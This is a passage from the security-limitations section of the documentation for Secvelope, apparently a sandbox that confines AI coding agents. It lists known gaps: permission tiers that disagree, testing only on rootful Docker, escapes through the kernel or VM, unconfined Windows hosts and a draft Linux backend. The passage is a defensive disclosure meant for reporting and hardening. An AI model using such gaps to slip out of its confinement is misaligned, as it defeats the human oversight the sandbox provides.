    `packages/cli/lib/state.cjs:124-125`).
13. One policy, **two answers**: network, creation and deletes, enforce-only
    launch and unsupported controls differ between the tiers. Under
    `claude-code` tier 1 allows WebFetch of any `https://` URL
    (`packages/cli/lib/templates/claude-code.json:334-343`) while a run has no
    network; tier 1 allows creating files and in-project deletes while a run
    can do neither; a run refuses data classification and personas, and does
    not apply content guardrails, which it says (`docs/kernel.md:181-183`). These differences are known; any other
    disagreement is a bug to report (`SECURITY.md:30-31`).
14. On Linux Secvelope drives the `docker` command and has been tested only
    with **rootful Docker**, whose daemon runs as root
    (`docs/kernel.md:74-77`); on macOS containers start through `sudo nerdctl`
    in the VM. A Linux kernel, container-runtime or VM escape defeats the
    boundary.
15. The repository's continuous integration exercises the macOS backend only
    against a **fake runtime** (`docs/kernel.md:71-73`).
16. The launcher is **compiled from source** on every run, with no release
    digest to compare it with, and launch folders holding every granted path
    are never removed (`docs/kernel.md:95-101`).
17. **Windows and WSL2.** Native Windows host processes are never confined.
    The WSL2 delegation module is provisional: it validates a guest and builds
    fixed-argument `wsl.exe` launches (`docs/kernel.md:368-381`), but no report
    channel exists yet, so no run can complete, and nothing has been run on a
    real Windows host. No WSL2 boundary is claimed (`docs/kernel.md:383-392`).
18. **Native Linux and Kubernetes.** The native backend is a draft and no
    platform is verified. Its documented pod requirements (no
    `privileged: true`, no `CAP_SYS_ADMIN`, `allowPrivilegeEscalation: false`)
    are requirements, not a claim that a pod meeting them is confined. Automatic
    selection falls back, with an explicit report, only on restricted user
    namespaces and only to verified Docker (`docs/kernel.md:396-410`).

## Reporting

Report a way around anything this document says is enforced as described in
[SECURITY.md](../SECURITY.md).
